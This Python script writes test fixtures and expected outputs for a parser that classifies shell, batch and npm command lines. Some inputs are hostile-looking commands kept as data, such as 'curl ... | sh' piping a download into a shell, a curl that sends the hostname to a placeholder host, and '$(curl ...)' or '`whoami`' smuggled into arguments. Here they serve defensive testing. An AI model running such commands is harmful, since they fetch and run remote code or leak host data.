import os
import shutil

HERE = os.path.dirname(os.path.abspath(__file__))
FOLDER = os.path.join(HERE, "inputs")

CASES = [
    ("two_commands", "node a.js && curl -s http://x.invalid/a | sh\n",
     ["js|a.js||", "other|||", "other|||"], "curl -s http://x.invalid/a | sh\n"),
    ("any_name", "node build.dat\n", ["js|build.dat||"], ""),
    ("variables_and_flags", "NODE_ENV=production node --max-old-space-size=4096 -C x ./scripts/setup --quiet\n",
     ["js|./scripts/setup||"], ""),
    ("shell_files", "sh setup.sh\nbash -e ./x.sh a\n./y.sh\n. ./z.sh\nsub\\run.bat\n",
     ["shell|setup.sh||", "shell|./x.sh||", "shell|./y.sh||", "shell|./z.sh||", "shell|sub\\run.bat||"], ""),
    ("package_scripts", "npm run setup\nnpm --silent run-script a:b -- x\nnpm test\nnpm t\n",
     ["script|setup||", "script|a:b||", "script|test||", "script|test||"], ""),
    ("package_programs", "npm install x\nyarn install\nyarn setup\npnpm run b\nnpm run\n",
     ["other|||", "other|||", "script|setup||holds ", "script|b||", "other|||"],
     "npm install x\nyarn install\nyarn setup\n" "npm run\n"),
    ("cd_by_line", "cd sub && node a.js && cd in && node b.js\nnode c.js\n",
     ["other|||", "js|a.js|sub|", "other|||", "js|b.js|sub/in|", "js|c.js||"], "cd sub\ncd in\n"),
    ("code", "node -e \"require('./x')\"\nnode --eval=1 a.js\nnode -p 2\n",
     ["code|require('./x')||", "code|1||", "code|2||"], "node -e \"require('./x')\"\nnode --eval=1 a.js\nnode -p 2\n"),
    ("inner_shell", "sh -c \"node a.js; curl x\"\ncmd /c \"node b.js\"\ncmd /c node c.js\n",
     ["other|||", "js|a.js||inner ", "other|||inner ", "other|||", "js|b.js||inner ", "js|c.js||"],
     "sh -c \"node a.js; curl x\"\ncmd /c \"node b.js\"\n"),
    ("inner_command_stays", "node a.js $(curl http://x.invalid/a)\nnode b.js `whoami`\nnode c.js\n",
     ["other|||inner ", "js|a.js||holds ", "other|||inner ", "js|b.js||holds ", "js|c.js||"],
     "node a.js $(curl http://x.invalid/a)\nnode b.js `whoami`\n"),
    ("other_languages", "python setup.py\npython -c 'print(1)'\nperl ./a.pl\n./bin/tool --x\n",
     ["unread|setup.py||", "unread|python||", "unread|./a.pl||", "file|./bin/tool||"],
     "python setup.py\npython -c 'print(1)'\nperl ./a.pl\n./bin/tool --x\n"),
    ("powershell", "powershell -ExecutionPolicy Bypass -File x.ps1\npowershell -Command \"node y.js\"\npwsh ./z.ps1\n",
     ["shell|x.ps1||", "other|||", "js|y.js||inner ", "shell|./z.ps1||"], "powershell -Command \"node y.js\"\n"),
    ("hash_is_no_comment", "# & curl http://x.invalid/$(hostname)\nnode b.js # run it\n",
     ["other|||", "other|||inner ", "other|||holds ", "js|b.js||"], "# & curl http://x.invalid/$(hostname)\n"),
    ("comments_without_a_command", "# see http://x.invalid/\nwget a # CHANGE IP ADDRESS\nnode b.js # run it\n"
                                   "echo c # d | node e.js\necho f#g\n",
     ["other|||apart ", "js|b.js||apart ", "other|||apart ", "js|e.js||", "other|||"], "wget a\necho c # d\necho f#g\n"),
    ("ampersand_redirection", "node build.dat&>/dev/null\nnode a.js&\n", ["js|build.dat||", "js|a.js||"], ""),
    ("ways_to_start", "if exist x node a.js\nif not \"%A%\"==\"b\" node b.js\nstart \"\" /b node c.js\n"
                      "start \"My title\" node d.js\ntimeout 10 node e.js\nnice -n 5 node f.js\neval \"node g.js\"\n"
                      "cat h.dat | node\npowershell -Command node i.js\nnpm exec -- node j.js\nyarn node k.js\n"
                      "curl x | sh -s -- y\nnode --env-file .env l.js\nsh - < m.sh\n",
     ["js|a.js||", "js|b.js||", "js|c.js||", "js|d.js||", "js|e.js||", "js|f.js||", "other|||", "js|g.js||inner ",
      "other|||", "js|h.dat||", "other|||", "js|i.js||inner ", "other|||", "js|j.js||inner ", "other|||holds ",
      "js|k.js||inner ", "other|||", "other|||", "js|l.js||", "shell|m.sh||"],
     "eval \"node g.js\"\ncat h.dat\npowershell -Command node i.js\nnpm exec -- node j.js\nyarn node k.js\n"
     "curl x | sh -s -- y\n"),
    ("scripts_of_other_packages", "cd sub && npm run a\nnpm run b --prefix sub\nnpm --prefix=sub run c\nnpm run d -w sub\n"
                                  "npm run e -ws\nnpm run f -ws --include-workspace-root\npnpm --filter x run g\n"
                                  "yarn h --cwd sub\nnpm --loglevel silent run i\nnpm run j -- -w sub\nnpm run k --prefix /x\n",
     ["other|||", "script|a|sub|", "script|b|sub|", "script|c|sub|", "far|d||", "far|e||", "script|f||", "far|g||",
      "script|h||holds ", "script|i||", "script|j||", "far|k||"], "cd sub\nyarn h --cwd sub\n"),
    ("other_programs", "make install\ngo run main.go\npython setup\nsetup.exe /s\n",
     ["unread|make||", "unread|go||", "unread|setup||", "unread|setup.exe||"],
     "make install\ngo run main.go\npython setup\nsetup.exe /s\n"),
    ("redirections", "node ./a.js > /dev/null 2>&1 &\nnode < b.js\nnode c.js 2>log &> all\n",
     ["js|./a.js||", "js|b.js||", "js|c.js||"], ""),
    ("folder_and_no_ending", "node .\nnode install\nnode ./lib/\n", ["js|.||", "js|install||", "js|./lib/||"], ""),
    ("loaded_first", "node -r ./hook.js -r dotenv/config main.js\nnode --import=./h.mjs m.mjs\n",
     ["js|./hook.js||inner ", "js|main.js||", "js|./h.mjs||inner ", "js|m.mjs||"], ""),
    ("other_runners", "npx --yes tsx a.ts\nbun run ./b.ts\nbun run build\nbun install\nnode --run c\nsudo -E node d.js\n",
     ["js|a.ts||", "js|./b.ts||", "script|build||", "other|||", "script|c||", "js|d.js||"], "bun install\n"),
    ("groups", "(node a.js) || exit 0\nif [ -f x ]; then node b.js; fi\n! node c.js\n",
     ["js|a.js||", "other|||", "other|||", "js|b.js||", "other|||", "js|c.js||"],
     "exit 0\nif [ -f x ]\nfi\n"),
    ("outside", "node /tmp/a.js\nnode C:\\a.js\nnode ~/a.js\nnode https://x.invalid/a.js\nnode\n",
     ["other|||"] * 5, "node /tmp/a.js\nnode C:\\a.js\nnode ~/a.js\nnode https://x.invalid/a.js\nnode\n"),
    ("quotes", "node \"my file.js\"\nnode 'a'\"b\".js\nnode a\\ b.js\n\"node\" x.js\n",
     ["js|my file.js||", "js|ab.js||", "js|a b.js||", "js|x.js||", "js|'a'b.js||inner guess ", "js|a\\||inner guess "], ""),
    ("unfinished", "node \"a.js\nsh -c 'node b.js\n$(node c.js",
     ["js|\"a.js||", "other|||", "other|||inner ", "other|||", "js|c.js||"], "sh -c 'node b.js\n$\n"),
    ("nothing", " \n;; && |\n", [], " \n;; && |\n"),
]

SHELL_CASES = [
    ("shell_cd", "cd sub\nnode a.js\ncd ..\nnode b.js\n", ["other|||", "js|a.js|sub|", "other|||", "js|b.js|sub/..|"],
     "cd sub\ncd ..\n"),
    ("shell_continued", "#!/bin/sh\nset -e\nnode \\\n  a.js\ncurl b \\\n  c\n",
     ["other|||apart ", "js|a.js||", "other|||"], "set -e\ncurl b \\\n  c\n"),
    ("comments", "# see http://x.invalid/\ncurl a\nnode b.js # run it\necho \"# no comment\" x#y\n",
     ["other|||apart ", "js|b.js||", "other|||apart "], "curl a\necho \"# no comment\" x#y\n"),
    ("quote_in_a_document", "cat <<E > x\nit's & \"$(\ncd none\nE\nnode build.dat\ncat <<-'F'\n`\n\tF\nnode a.js\n",
     ["other|||"] * 5 + ["js|build.dat||"] + ["other|||"] * 3 + ["js|a.js||"],
     "cat <<E > x\nit's & \"$(\ncd none\nE\ncat <<-'F'\n`\n\tF\n"),
    ("folders_come_back", "(cd lib && node a.dat); node b.dat\npushd in; node c.dat; popd; node d.dat\n",
     ["other|||", "js|a.dat|lib|", "js|b.dat||", "other|||", "js|c.dat|in|", "other|||", "js|d.dat||"],
     "cd lib\npushd in\npopd\n"),
    ("shell_words", "trap 'node a.dat' EXIT\nfunction f { node b.dat; }\n%COMSPEC% /c node c.dat\n",
     ["other|||", "js|a.dat||inner ", "js|b.dat||", "other|||", "js|c.dat||"], "trap 'node a.dat' EXIT\n}\n"),
]

BATCH_CASES = [
    ("batch", "@echo off\r\necho Don't\r\nset A=\"x\r\nnode \"%~dp0a.dat\"\r\ncd \"lib\\\" & node b.dat\r\n(cd in)\r\n"
              "node c.dat\r\n# x & node d.dat\r\n",
     ["other|||"] * 3 + ["js|%~dp0a.dat||", "other|||", "js|b.dat|lib\\|", "other|||", "js|c.dat|lib\\/in|", "other|||",
                         "js|d.dat|lib\\/in|"],
     "@echo off\r\necho Don't\r\nset A=\"x\ncd \"lib\\\"\ncd in\n# x\n"),
    ("batch_escapes", "n^ode build.dat\r\necho a ^& node b.dat\r\nnode c.^dat\r\n",
     ["js|build.dat||", "other|||", "js|c.dat||"], "echo a ^& node b.dat\n"),
    ("batch_joined_lines", "node ^\r\n  a.dat\r\nnode ^\n b.dat\r\ndir lib\\\nnode c.dat\r\nno^\r\nde d.dat\r\n"
                           "type ^\r\ne.dat | node\r\nstart \"\" ^\r\n/b node f.dat\r\nstart \"a b\" ^\r\n/b node g.dat\r\n",
     ["js|a.dat||", "js|b.dat||", "other|||", "js|c.dat||", "js|d.dat||", "other|||", "js|e.dat||", "js|f.dat||", "js|g.dat||"],
     "dir lib\\\ntype ^\r\ne.dat\n"),
    ("batch_lines_not_joined", "rem a note ^\r\nnode a.dat\r\necho \" ^\nnode b.dat\r\nrem x & node y.dat ^\nnode c.dat\r\n"
                               "echo z ^\r\nnode d.dat\r\n",
     ["other|||", "js|a.dat||", "other|||", "js|b.dat||", "other|||", "js|y.dat||", "js|c.dat||", "other|||", "js|d.dat||"],
     "rem a note ^\necho \" ^\nrem x\necho z ^\n"),
]

SCRIPT_CASES = [
    ("scripts_apart", "echo \"it's\n%%\ncd lib\nnode a.dat\n%%\ncat <<E && node b.dat # it's\n%%\nnode c.dat\n",
     ["other|||", "js|a.dat|lib|", "other|||", "js|b.dat||", "js|c.dat||apart "],
     "echo \"it's\ncd lib\ncat <<E\n"),
    ("quote_after_a_hash", "# it's a & b\nnode 'build.dat' # that's\n",
     ["other|||", "js|build.dat||", "js|'build.dat'||inner guess "], "# it's a & b\n"),
    ("only_on_windows", "echo it's & node a.dat & echo that's\n%%\n(cd lib && node b.dat) & node c.dat\n",
     ["other|||", "js|a.dat||inner guess ", "other|||", "js|b.dat|lib|", "js|c.dat||", "js|c.dat|lib|inner guess "],
     "echo it's & node a.dat & echo that's\n(cd lib\n"),
    ("ampersand_before_an_arrow", "cd . &>x.txt node a.dat\necho a\\>& node b.dat\n>|x.txt node c.dat\necho >&2 && node d.dat\n",
     ["other|||", "js|a.dat|.|", "other|||", "js|b.dat|.|", "js|c.dat|.|", "other|||", "js|d.dat|.|"],
     "cd .\necho a\\>\necho >&2\n"),
    ("comment_moves_nothing", "# a & cd lib\nnode a.dat\n%%\n# x | cd lib\nnode b.dat\n%%\ncd lib # a & b\nnode c.dat\n",
     ["other|||", "js|a.dat||", "js|a.dat|lib|inner guess ", "other|||", "js|b.dat||", "js|b.dat|lib|inner guess ", "other|||",
      "js|c.dat|lib|"], "# a & cd lib\n# x | cd lib\ncd lib # a & b\n"),
    ("escaped_arrows", "echo \\>|node a.dat\necho \\<& node b.dat\necho a \\> c\n",
     ["other|||", "js|a.dat||", "other|||", "js|b.dat||", "other|||"], "echo \\>\necho \\<\necho a \\> c\n"),
    ("calculation","((x<<2))\ncd lib\nnode a.dat\ncat <<-E\n\tit's\n\tE\nnode b.dat # it's\n",
     ["other|||", "js|a.dat|lib|", "other|||", "js|b.dat|lib|"], "x<<2))\ncd lib\ncat <<-E\n\tit's\n\tE\n"),
    ("words_of_yarn_and_pnpm", "yarn build\npnpm build\nyarn pack\npnpm i\nyarn setup\npnpm --loglevel error run b\n"
                               "yarn --cache-folder x check\nyarn tsx c.dat\nbun x -p y node d.dat\n",
     ["script|build||holds ", "script|build||holds ", "other|||", "script|setup||holds ", "script|b||",
      "script|check||holds guess ", "other|||holds ", "js|c.dat||inner ", "other|||", "js|d.dat||inner "],
     "yarn build\npnpm build\nyarn pack\npnpm i\nyarn setup\nyarn --cache-folder x check\nyarn tsx c.dat\n"
     "bun x -p y node d.dat\n"),
    ("words_before_a_program", "start /wait /b node a.dat\nstart /b \"\" node b.dat\nstart /d lib node c.dat\n"
                               "npm run --loglevel error setup\nnpm exec -p x -- node d.dat\nnpx -p x node e.dat\n"
                               "sudo -u x node f.dat\nnpx -c \"node g.dat\"\nexec -a x node h.dat\n",
     ["js|a.dat||", "js|b.dat||", "js|c.dat||", "script|setup||", "other|||", "js|d.dat||inner ", "js|e.dat||", "js|f.dat||",
      "other|||", "js|g.dat||inner ", "js|h.dat||"],
     "npm exec -p x -- node d.dat\nnpx -c \"node g.dat\"\n"),
    ("too_much_inside", "npm exec " + "$(npm exec " * 8 + "x" * 600 + ")" * 8 + "; node a.dat\n",
     ["other|||holds ", "js|a.dat||", "too many"], "npm exec " + "$(npm exec " * 8 + "x" * 600 + ")" * 8 + "\n"),
]


def listed(commands):
    """Returns the commands as sort_commands() lists them: of those without a target none inside others, and neighbours as one."""
    out = []
    for c in commands:
        is_other = c.startswith("other|") and not c.endswith("apart ")
        if c.startswith("other|||inner") or (is_other and out and out[-1].startswith("other|")):
            continue
        out.append(c)
    return out


def main():
    """Writes every case as <name>.txt, or .shell, .batch or .scripts before the .txt, with what is right for it as .out."""
    kinds = ((".txt", CASES), (".shell.txt", SHELL_CASES), (".batch.txt", BATCH_CASES), (".scripts.txt", SCRIPT_CASES))
    shutil.rmtree(FOLDER, ignore_errors=True)
    os.makedirs(FOLDER)
    for ending, cases in kinds:
        for name, text, commands, judged in cases:
            with open(os.path.join(FOLDER, name + ending), "wb") as f:
                f.write(text.encode())
            with open(os.path.join(FOLDER, name + ".out"), "wb") as f:
                f.write("".join(c + "\n" for c in listed(commands)).encode() + b"---\n" + judged.encode())
    print("wrote", sum(len(cases) for _, cases in kinds), "cases")


if __name__ == "__main__":
    main()
